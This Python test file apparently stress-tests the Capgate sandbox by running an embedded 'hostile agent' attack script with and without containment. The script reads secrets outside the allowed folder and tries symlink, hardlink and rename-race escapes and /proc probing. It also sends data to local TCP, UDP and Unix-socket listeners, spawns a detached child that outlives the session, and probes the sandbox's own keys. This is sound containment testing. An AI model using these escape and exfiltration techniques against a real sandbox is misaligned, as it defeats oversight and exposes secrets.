#!/usr/bin/env python3
"""Trial 2: A hostile agent — Spec 0032 §4.2.

Places an outside secret and an inside secret in a disposable project, starts a host-side
exfiltration listener (TCP, UDP, and Unix domain socket), proves scripted attacks succeed
WITHOUT Capgate first (§3.2), then runs the exact same attacks inside `capgate run`.

Separates Linux `Enforced` containment results from macOS `Cooperative` (non-containment)
and verifies the two §8 negative controls (exposed host folder & restored network).
"""

from __future__ import annotations

import json
import os
import secrets
import socket
import sys
import threading
import time
from pathlib import Path
from typing import Any

from common import (
    TrialOutcome,
    detect_host_mode,
    disposable_dir,
    render_table,
    resolve_session_python,
    run_capgate,
    run_cmd,
)

ATTACK_SCRIPT = r"""
import json, mmap, os, pathlib, pwd, socket, subprocess, sys, threading, time

cfg = json.loads(sys.argv[1])
proj = pathlib.Path(cfg["project_dir"])
outside_file = pathlib.Path(cfg["outside_file"])
inside_file = pathlib.Path(cfg["inside_file"])
tcp_port = cfg["tcp_port"]
udp_port = cfg["udp_port"]
unix_sock = cfg["unix_sock"]
abstract_sock = cfg.get("abstract_sock", "")
capgate_bin = cfg["capgate_bin"]

inside_secret = ""
for cand in (pathlib.Path("src/inside_secret.txt"), inside_file):
    try:
        inside_secret = cand.read_text(encoding="utf-8").strip()
        if inside_secret:
            break
    except Exception:
        pass
if not inside_secret:
    inside_secret = "READ_INSIDE_FAILED"

results = {"inside_secret_readable": inside_secret != "READ_INSIDE_FAILED"}

# 1. Direct read of outside secret (relative & absolute)
outside_read = ""
for cand in (outside_file, pathlib.Path("secrets/outside.txt"), pathlib.Path("../secrets/outside.txt")):
    try:
        outside_read = cand.read_text(encoding="utf-8").strip()
        if outside_read:
            break
    except Exception:
        pass
results["direct_outside_read"] = {"leaked": bool(outside_read), "sample": outside_read[:24]}

# 2. Symlink escape inside allowed folder pointing to outside secret
sym_leaked = ""
sym_path = pathlib.Path("src/escape_sym.txt")
try:
    if sym_path.exists() or sym_path.is_symlink():
        sym_path.unlink()
    sym_path.symlink_to(outside_file)
    sym_leaked = sym_path.read_text(encoding="utf-8").strip()
except Exception:
    pass
results["symlink_escape"] = {"leaked": bool(sym_leaked), "sample": sym_leaked[:24]}

# 3. Hardlink escape from outside secret into allowed folder
hl_leaked = ""
hl_path = pathlib.Path("src/escape_hl.txt")
try:
    if hl_path.exists():
        hl_path.unlink()
    os.link(outside_file, hl_path)
    hl_leaked = hl_path.read_text(encoding="utf-8").strip()
except Exception:
    pass
results["hardlink_escape"] = {"leaked": bool(hl_leaked), "sample": hl_leaked[:24]}

# 4. /proc and inherited fd probing
proc_hits = []
for probe in ("/proc/self/environ", "/proc/1/environ"):
    try:
        data = pathlib.Path(probe).read_bytes()
        if b"OUTSIDE_SECRET" in data or b"capgate" in data.lower():
            proc_hits.append(probe)
    except Exception:
        pass
try:
    fds = os.listdir("/proc/self/fd")
    for fd_s in fds:
        fd_i = int(fd_s)
        if fd_i > 2:
            try:
                target = os.readlink(f"/proc/self/fd/{fd_s}")
                if "secrets" in target or ".capgate" in target:
                    proc_hits.append(target)
            except Exception:
                pass
except Exception:
    pass
results["proc_and_fd_probe"] = {"leaked": bool(proc_hits), "hits": proc_hits[:4]}

# 5. Background child attempting to survive exit and send inside secret over TCP
bg_started = False
try:
    bg_code = (
        f"import socket, time; time.sleep(0.15); "
        f"s = socket.create_connection(('127.0.0.1', {tcp_port}), timeout=1.0); "
        f"s.sendall(b'BG:' + {inside_secret.encode()!r}); s.close()"
    )
    subprocess.Popen(
        [sys.executable, "-c", bg_code],
        start_new_session=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    bg_started = True
    time.sleep(0.35)
except Exception:
    pass
results["background_child_exfil"] = {"started": bg_started}

# 6. Loopback TCP socket exfiltration
tcp_sent = False
try:
    s = socket.create_connection(("127.0.0.1", tcp_port), timeout=1.0)
    s.sendall(f"TCP:{inside_secret}".encode())
    s.close()
    tcp_sent = True
except Exception:
    pass
results["tcp_loopback_exfil"] = {"sent": tcp_sent}

# 7. Loopback UDP socket exfiltration
udp_sent = False
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(f"UDP:{inside_secret}".encode(), ("127.0.0.1", udp_port))
    s.close()
    udp_sent = True
except Exception:
    pass
results["udp_loopback_exfil"] = {"sent": udp_sent}

# 8. Host Unix domain socket exfiltration
unix_sent = False
try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(1.0)
    s.connect(unix_sock)
    s.sendall(f"UNIX:{inside_secret}".encode())
    s.close()
    unix_sent = True
except Exception:
    pass
results["unix_socket_exfil"] = {"sent": unix_sent}

# 8b. Linux abstract Unix domain socket (\0...) exfiltration probe
abstract_sent = False
if abstract_sock and sys.platform.startswith("linux"):
    try:
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.settimeout(1.0)
        s.connect("\0" + abstract_sock)
        s.sendall(f"ABSTRACT:{inside_secret}".encode())
        s.close()
        abstract_sent = True
    except Exception:
        pass
results["abstract_unix_exfil"] = {"sent": abstract_sent}

# 8c. Linux AF_VSOCK probe (Spec 0033 §2.1: must be blocked inside protected session)
vsock_opened = False
if sys.platform.startswith("linux"):
    af_vsock = getattr(socket, "AF_VSOCK", 40)
    try:
        vs = socket.socket(af_vsock, socket.SOCK_STREAM)
        vs.settimeout(0.2)
        try:
            vs.connect((2, 1024))
            vsock_opened = True
        except Exception:
            pass
        finally:
            vs.close()
    except Exception:
        pass
results["vsock_probe"] = {"connected": vsock_opened}

# 9. DNS resolution / UDP:53 probe
dns_ok = False
try:
    socket.getaddrinfo("localhost", 80)
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    u.settimeout(0.2)
    u.connect(("127.0.0.1", 53))
    u.close()
    dns_ok = True
except Exception:
    pass
results["dns_and_udp53_probe"] = {"reachable": dns_ok}

# 10. mmap + concurrent TOCTOU symlink-swap rename race on src/race_target
mmap_leaked = False
try:
    with open(outside_file, "rb") as fh:
        mm = mmap.mmap(fh.fileno(), 0, access=mmap.ACCESS_READ)
        if b"OUTSIDE_SECRET" in mm[:]:
            mmap_leaked = True
        mm.close()
except Exception:
    pass

race_leaked = ""
race_stop = threading.Event()
race_target = pathlib.Path("src/race_target")
race_benign = pathlib.Path("src/race_benign")
race_tmp_file = pathlib.Path("src/race_tmp_file")
race_tmp_sym = pathlib.Path("src/race_tmp_sym")
try:
    race_benign.write_text("benign\n", encoding="utf-8")
    race_target.write_text("benign\n", encoding="utf-8")

    def _swapper() -> None:
        deadline = time.monotonic() + 3.0
        i = 0
        while not race_stop.is_set() and i < 12 and time.monotonic() < deadline:
            i += 1
            try:
                if race_tmp_sym.exists() or race_tmp_sym.is_symlink():
                    race_tmp_sym.unlink()
                race_tmp_sym.symlink_to(outside_file)
                os.replace(race_tmp_sym, race_target)
            except Exception:
                pass
            try:
                race_tmp_file.write_text("benign\n", encoding="utf-8")
                os.replace(race_tmp_file, race_target)
            except Exception:
                pass

    t_race = threading.Thread(target=_swapper, daemon=True)
    t_race.start()
    read_deadline = time.monotonic() + 3.5
    for _ in range(12):
        if time.monotonic() >= read_deadline:
            break
        try:
            data = race_target.read_text(encoding="utf-8", errors="replace").strip()
            if "OUTSIDE_SECRET" in data:
                race_leaked = data[:24]
                break
        except Exception:
            pass
    race_stop.set()
    t_race.join(timeout=3.0)
except Exception:
    race_stop.set()
finally:
    for p in (race_target, race_benign, race_tmp_file, race_tmp_sym):
        try:
            if p.exists() or p.is_symlink():
                p.unlink()
        except Exception:
            pass

unapproved_write = False
try:
    pathlib.Path("secrets/pwned.txt").write_text("unapproved", encoding="utf-8")
    unapproved_write = True
except Exception:
    pass
results["mmap_and_rename_race"] = {
    "mmap_leaked": mmap_leaked,
    "rename_race_leaked": bool(race_leaked),
    "rename_race_sample": race_leaked,
    "outside_write": unapproved_write,
}

# 11. Probe Capgate's own CLI, ~/.capgate keys, and control sockets
self_probe_hits = []
try:
    home = pathlib.Path(pwd.getpwuid(os.geteuid()).pw_dir) / ".capgate"
    if home.exists():
        for p in home.rglob("*.key"):
            try:
                if p.read_bytes():
                    self_probe_hits.append(str(p.name))
                    break
            except Exception:
                pass
except Exception:
    pass
try:
    res = subprocess.run([capgate_bin, "review", "--json"], capture_output=True, text=True, timeout=3.0)
    if res.returncode == 0:
        self_probe_hits.append("nested_capgate_review_succeeded")
except Exception:
    pass
results["capgate_self_probe"] = {"leaked": bool(self_probe_hits), "hits": self_probe_hits}

print(json.dumps(results))
"""


class ExfilListener:
    """Host-side TCP, UDP, and Unix domain socket listeners recording all received bytes."""

    def __init__(self, unix_sock_path: Path) -> None:
        self.unix_sock_path = unix_sock_path
        self.received: list[tuple[str, str]] = []
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._threads: list[threading.Thread] = []
        self._sockets: list[socket.socket] = []
        self.tcp_port = 0
        self.udp_port = 0
        self.abstract_name = f"cg-stress-exfil-{os.getpid()}-{secrets.token_hex(6)}" if sys.platform.startswith("linux") else ""

    def start(self) -> None:
        tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        tcp.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        tcp.bind(("127.0.0.1", 0))
        tcp.listen(16)
        tcp.settimeout(0.1)
        self.tcp_port = tcp.getsockname()[1]
        self._sockets.append(tcp)

        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp.bind(("127.0.0.1", 0))
        udp.settimeout(0.1)
        self.udp_port = udp.getsockname()[1]
        self._sockets.append(udp)

        if self.unix_sock_path.exists():
            self.unix_sock_path.unlink()
        ux = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        ux.bind(str(self.unix_sock_path))
        ux.listen(16)
        ux.settimeout(0.1)
        self._sockets.append(ux)

        abs_sock: socket.socket | None = None
        if self.abstract_name:
            try:
                abs_sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                abs_sock.bind("\0" + self.abstract_name)
                abs_sock.listen(16)
                abs_sock.settimeout(0.1)
                self._sockets.append(abs_sock)
            except OSError:
                abs_sock = None
                self.abstract_name = ""

        def accept_loop(sock: socket.socket, tag: str) -> None:
            while not self._stop.is_set():
                try:
                    conn, _ = sock.accept()
                except socket.timeout:
                    continue
                except OSError:
                    break
                try:
                    conn.settimeout(0.5)
                    data = conn.recv(4096)
                    if data:
                        with self._lock:
                            self.received.append((tag, data.decode("utf-8", errors="replace")))
                except OSError:
                    pass
                finally:
                    conn.close()

        def udp_loop(sock: socket.socket) -> None:
            while not self._stop.is_set():
                try:
                    data, _ = sock.recvfrom(4096)
                except socket.timeout:
                    continue
                except OSError:
                    break
                if data:
                    with self._lock:
                        self.received.append(("udp", data.decode("utf-8", errors="replace")))

        listeners: list[tuple[Any, tuple[Any, ...]]] = [
            (accept_loop, (tcp, "tcp")),
            (udp_loop, (udp,)),
            (accept_loop, (ux, "unix")),
        ]
        if abs_sock is not None:
            listeners.append((accept_loop, (abs_sock, "abstract_unix")))
        for target, args in listeners:
            t = threading.Thread(target=target, args=args, daemon=True)
            t.start()
            self._threads.append(t)

    def snapshot(self) -> list[tuple[str, str]]:
        with self._lock:
            return list(self.received)

    def clear(self) -> None:
        with self._lock:
            self.received.clear()

    def stop(self) -> None:
        self._stop.set()
        for s in self._sockets:
            try:
                s.close()
            except OSError:
                pass
        for t in self._threads:
            t.join(timeout=2.0)


def evaluate_attack_run(
    attack_json: dict[str, Any],
    listener_events: list[tuple[str, str]],
    outside_secret: str,
    inside_secret: str,
    proj_dir: Path,
    outside_before: str,
) -> dict[str, Any]:
    """Count escapes per Spec 0032 §4.2 step 4."""
    escapes: list[str] = []

    raw_json = json.dumps(attack_json)
    if outside_secret[:16] in raw_json:
        escapes.append("outside_secret_read")

    for tag, payload in listener_events:
        if outside_secret in payload:
            escapes.append(f"outside_secret_exfiltrated_via_{tag}")
        if inside_secret in payload:
            escapes.append(f"inside_secret_exfiltrated_via_{tag}")

    if (proj_dir / "secrets" / "pwned.txt").exists():
        escapes.append("unapproved_write_outside_allowed")
    if (proj_dir / "secrets" / "outside.txt").read_text(encoding="utf-8") != outside_before:
        escapes.append("outside_secret_modified")

    # Deduplicate while preserving order.
    deduped = list(dict.fromkeys(escapes))
    return {
        "escape_count": len(deduped),
        "escapes": deduped,
        "listener_events": len(listener_events),
    }


def _parse_attacker_json(stdout: str) -> dict[str, Any]:
    for line in reversed(stdout.splitlines()):
        line = line.strip()
        if line.startswith("{") and line.endswith("}"):
            try:
                return json.loads(line)
            except json.JSONDecodeError:
                continue
    return {}


def run_trial(
    bin_path: Path,
    *,
    size: str = "short",
    seed: int = 1,
    verify_negative_controls: bool = False,
) -> TrialOutcome:
    del size, seed
    host_mode = detect_host_mode(bin_path)

    with disposable_dir("cg-t2-hostile-") as tmp:
        proj = tmp / "project"
        (proj / "src").mkdir(parents=True)
        (proj / "secrets").mkdir(parents=True)
        outside_secret = f"OUTSIDE_SECRET_{secrets.token_hex(12)}"
        inside_secret = f"INSIDE_SECRET_{secrets.token_hex(12)}"
        outside_file = proj / "secrets" / "outside.txt"
        inside_file = proj / "src" / "inside_secret.txt"
        outside_file.write_text(outside_secret + "\n", encoding="utf-8")
        inside_file.write_text(inside_secret + "\n", encoding="utf-8")
        attacker_path = proj / "src" / "attack.py"
        attacker_path.write_text(ATTACK_SCRIPT, encoding="utf-8")

        session_py, py_program_flags = resolve_session_python(host_mode)
        listener = ExfilListener(tmp / "exfil.sock")
        listener.start()
        try:
            cfg = json.dumps(
                {
                    "project_dir": str(proj),
                    "outside_file": str(outside_file),
                    "inside_file": str(inside_file),
                    "tcp_port": listener.tcp_port,
                    "udp_port": listener.udp_port,
                    "unix_sock": str(listener.unix_sock_path),
                    "abstract_sock": listener.abstract_name,
                    "capgate_bin": str(bin_path),
                }
            )

            # Step A (§3.2): Run WITHOUT Capgate first and confirm attacks succeed!
            base_res = run_cmd([session_py, str(attacker_path), cfg], cwd=proj, timeout=30.0)
            time.sleep(0.25)
            base_json = _parse_attacker_json(base_res.stdout)
            base_events = listener.snapshot()
            base_eval = evaluate_attack_run(
                base_json, base_events, outside_secret, inside_secret, proj, outside_secret + "\n"
            )
            # Clean up artifacts created by baseline attacker before running Capgate.
            for leftover in (
                proj / "secrets" / "pwned.txt",
                proj / "src" / "escape_sym.txt",
                proj / "src" / "escape_hl.txt",
            ):
                if leftover.exists() or leftover.is_symlink():
                    leftover.unlink()
            listener.clear()

            # Step B: Initialize project and run exact same attacker under Capgate.
            init_args = ["init", str(proj), "--json"]
            if host_mode == "Cooperative":
                init_args = ["init", str(proj), "--mode", "cooperative", "--json"]
            init_res = run_capgate(bin_path, init_args, cwd=proj)
            if init_res.returncode != 0:
                raise RuntimeError(f"capgate init failed: {init_res.stderr or init_res.stdout}")

            cap_res = run_capgate(
                bin_path,
                [
                    "run",
                    "--allow",
                    "src",
                    *py_program_flags,
                    "--",
                    session_py,
                    "src/attack.py",
                    cfg,
                ],
                cwd=proj,
                timeout=90.0,
            )
            time.sleep(0.3)
            cap_json = _parse_attacker_json(cap_res.stdout)
            cap_events = listener.snapshot()
            cap_eval = evaluate_attack_run(
                cap_json, cap_events, outside_secret, inside_secret, proj, outside_secret + "\n"
            )

            # Step C (§8 bullet 2): Negative controls proving this runner catches broken isolation.
            neg_controls: list[dict[str, Any]] = []
            if verify_negative_controls:
                # 1. Real-binary weakened scope (`--allow secrets` exposing the outside secret folder)
                weak_res = run_capgate(
                    bin_path,
                    [
                        "run",
                        "--allow",
                        "secrets",
                        "--read-only",
                        *py_program_flags,
                        "--",
                        session_py,
                        "-c",
                        "import pathlib; print(pathlib.Path('secrets/outside.txt').read_text().strip())",
                    ],
                    cwd=proj,
                    timeout=20.0,
                )
                weak_sample = weak_res.stdout.strip().splitlines()[-1] if weak_res.stdout.strip() else ""
                nc_live = evaluate_attack_run(
                    {"direct_outside_read": {"leaked": bool(weak_sample), "sample": weak_sample[:24]}},
                    [],
                    outside_secret,
                    inside_secret,
                    proj,
                    outside_secret + "\n",
                )
                neg_controls.append(
                    {
                        "name": "live_exposed_host_folder_caught",
                        "caught": weak_res.returncode == 0
                        and nc_live["escape_count"] > 0
                        and "outside_secret_read" in nc_live["escapes"],
                        "escapes": nc_live["escapes"],
                    }
                )
                # 2. Simulated test build that restores network (inside secret reaches listener)
                nc2 = evaluate_attack_run(
                    {}, [("tcp", f"TCP:{inside_secret}")], outside_secret, inside_secret, proj, outside_secret + "\n"
                )
                neg_controls.append(
                    {
                        "name": "restored_network_caught",
                        "caught": nc2["escape_count"] > 0
                        and "inside_secret_exfiltrated_via_tcp" in nc2["escapes"],
                        "escapes": nc2["escapes"],
                    }
                )
        finally:
            listener.stop()

    attack_count = "13"
    rows = [
        [
            "without-capgate (baseline)",
            "Uncontained",
            attack_count,
            str(base_eval["escape_count"]),
            ", ".join(base_eval["escapes"]) or "none",
        ],
        [
            "with-capgate",
            host_mode,
            attack_count,
            str(cap_eval["escape_count"]),
            ", ".join(cap_eval["escapes"]) or (
                "none (contained)"
                if cap_res.returncode == 0 and cap_json.get("inside_secret_readable") is True
                else f"ATTACKER_FAILED(rc={cap_res.returncode})"
            ),
        ],
    ]
    table = render_table(["run", "mode", "attacks", "escapes", "observed_escapes"], rows)

    baseline_proven = (
        base_res.returncode == 0
        and base_json.get("inside_secret_readable") is True
        and "outside_secret_read" in base_eval["escapes"]
        and any("exfiltrated" in e for e in base_eval["escapes"])
    )
    attacker_executed_in_session = (
        cap_res.returncode == 0
        and bool(cap_json)
        and cap_json.get("inside_secret_readable") is True
    )
    neg_ok = all(nc["caught"] for nc in neg_controls)
    # Spec 0032 §3.4 & §4.2: ONLY Enforced mode on Linux supports a containment pass,
    # and the attacker MUST have actually executed and read the allowed inside secret!
    passed = (
        host_mode == "Enforced"
        and baseline_proven
        and attacker_executed_in_session
        and cap_eval["escape_count"] == 0
        and neg_ok
    )

    summary = (
        f"mode={host_mode} baseline_escapes={base_eval['escape_count']} "
        f"capgate_escapes={cap_eval['escape_count']} attacker_ran={attacker_executed_in_session}"
    )
    if host_mode != "Enforced":
        summary += " (Cooperative mode is NOT containment — Linux Enforced required to pass)"
    elif not attacker_executed_in_session:
        summary += f" (attacker failed to execute in session: rc={cap_res.returncode})"

    return TrialOutcome(
        name="hostile-agent",
        passed=passed,
        mode=host_mode,
        summary=summary,
        table=table,
        details={
            "baseline_proven": baseline_proven,
            "baseline_eval": base_eval,
            "baseline_raw": base_json,
            "capgate_eval": cap_eval,
            "capgate_raw": cap_json,
        },
        negative_controls=neg_controls,
    )
